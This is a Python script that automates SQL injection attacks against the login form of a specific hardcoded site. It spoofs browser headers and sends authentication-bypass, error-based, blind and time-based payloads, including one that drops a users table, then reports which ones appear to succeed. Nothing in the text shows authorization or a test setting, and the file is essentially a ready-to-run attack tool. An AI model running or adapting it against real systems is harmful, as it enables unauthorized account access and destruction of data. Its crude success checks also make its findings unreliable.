import requests
import time
import sys

def sql_injection_test(login_url):
    
    # Test payloads organized by type
    test_payloads = {
        "authentication_bypass": [
            "' OR '1'='1'-- ",
            "admin'--",
            "' OR 1=1--",
            "' OR ''='",
            "admin' OR '1'='1'--",
            "' OR 'a'='a'--",
            "') OR ('1'='1'--",
            "admin' #",
            "' OR 'x'='x'--",
            "admin'/*"
        ],
        "error_based": [
            "'",
            "';",
            "\"",
            "\";",
            "' AND 1=1--",
            "' AND 1=2--",
            "'; DROP TABLE users--",
            "' UNION SELECT 1,2,3--"
        ],
        "boolean_blind": [
            "' AND '1'='1",
            "' AND '1'='2",
            "' OR EXISTS(SELECT * FROM users)--",
            "' AND (SELECT COUNT(*) FROM users) > 0--"
        ],
        "time_based": [
            "' OR SLEEP(5)--",
            "'; WAITFOR DELAY '00:00:05'--",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--"
        ]
    }

    # Headers to mimic legitimate browser
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'Accept-Encoding': 'gzip, deflate',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'http://genesis2.spot',
        'Referer': 'http://genesis2.spot/login'
    }

    session = requests.Session()
    session.headers.update(headers)

    print(f"[*] Starting SQL Injection testing against: {login_url}")
    print("[*] Testing for various SQL injection vulnerabilities...\n")

    vulnerabilities_found = []

    # Test 1: Authentication Bypass
    print("[*] Testing Authentication Bypass...")
    for payload in test_payloads["authentication_bypass"]:
        try:
            # Adjust these form field names based on actual page structure
            test_data = {
                'username': payload,
                'password': 'test123',
                # Add other form fields if they exist
            }
            
            response = session.post(login_url, data=test_data, allow_redirects=False)
            
            # Check for successful login indicators
            success_indicators = [
                "dashboard", "welcome", "logout", "profile",
                "success", "logged in", "admin panel"
            ]
            
            for indicator in success_indicators:
                if indicator.lower() in response.text.lower():
                    vuln_info = f"Authentication Bypass - Payload: {payload}"
                    vulnerabilities_found.append(vuln_info)
                    print(f"[!] VULNERABILITY FOUND: {vuln_info}")
                    break
                    
        except Exception as e:
            print(f"[!] Error testing payload {payload}: {e}")

    # Test 2: Error-Based SQL Injection
    print("\n[*] Testing Error-Based SQL Injection...")
    for payload in test_payloads["error_based"]:
        try:
            test_data = {
                'username': payload,
                'password': 'test123',
            }
            
            response = session.post(login_url, data=test_data)
            
            # Common SQL error patterns
            error_patterns = [
                "sql", "mysql", "oracle", "database", "syntax",
                "error", "warning", "exception", "unclosed",
                "quote", "unterminated"
            ]
            
            for pattern in error_patterns:
                if pattern.lower() in response.text.lower():
                    vuln_info = f"Error-Based SQL Injection - Payload: {payload}"
                    vulnerabilities_found.append(vuln_info)
                    print(f"[!] VULNERABILITY FOUND: {vuln_info}")
                    break
                    
        except Exception as e:
            print(f"[!] Error testing payload {payload}: {e}")

    # Test 3: Boolean-Based Blind SQL Injection
    print("\n[*] Testing Boolean-Based Blind SQL Injection...")
    for payload in test_payloads["boolean_blind"][:2]:  # Test first few to avoid rate limiting
        try:
            test_data = {
                'username': payload,
                'password': 'test123',
            }
            
            response = session.post(login_url, data=test_data)
            # You would need to analyze response differences for boolean-based
            # This requires more sophisticated analysis
            
        except Exception as e:
            print(f"[!] Error testing payload {payload}: {e}")

    # Test 4: Time-Based Blind SQL Injection
    print("\n[*] Testing Time-Based Blind SQL Injection...")
    for payload in test_payloads["time_based"][:1]:  # Test one to avoid excessive delays
        try:
            start_time = time.time()
            
            test_data = {
                'username': payload,
                'password': 'test123',
            }
            
            response = session.post(login_url, data=test_data, timeout=10)
            end_time = time.time()
            
            response_time = end_time - start_time
            if response_time > 4:  # If response takes more than 4 seconds
                vuln_info = f"Time-Based Blind SQL Injection - Payload: {payload} (Response time: {response_time:.2f}s)"
                vulnerabilities_found.append(vuln_info)
                print(f"[!] VULNERABILITY FOUND: {vuln_info}")
                
        except requests.exceptions.Timeout:
            vuln_info = f"Time-Based Blind SQL Injection - Payload: {payload} (Request timed out)"
            vulnerabilities_found.append(vuln_info)
            print(f"[!] VULNERABILITY FOUND: {vuln_info}")

        except Exception as e:
            print(f"[!] Error testing payload {payload}: {e}")

    # Summary
    print(f"\n[*] Testing completed. Found {len(vulnerabilities_found)} potential vulnerabilities.")
    
    if vulnerabilities_found:
        print("\n[!] VULNERABILITIES SUMMARY:")
        for vuln in vulnerabilities_found:
            print(f"  - {vuln}")
    else:
        print("[*] No SQL injection vulnerabilities detected with current test payloads.")

    return vulnerabilities_found

def log_vulnerability(vuln_type, details=""):
    """Enhanced logging function"""
    timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
    log_entry = f"[{timestamp}] {vuln_type}"
    if details:
        log_entry += f" - {details}"
    print(log_entry)
    
    # You could also write to a file
    with open("sql_injection_test_results.txt", "a") as f:
        f.write(log_entry + "\n")

# Usage
if __name__ == "__main__":
    login_url = "http://genesis2.spot/login"
    
    # Before running, you should first inspect the page to get the correct form field names
    print("[*] IMPORTANT: First verify the actual form field names by inspecting the login page")
    print("[*] Common field names: username, user, email, password, pass, login, submit")
    
    # Run the test
    results = sql_injection_test(login_url)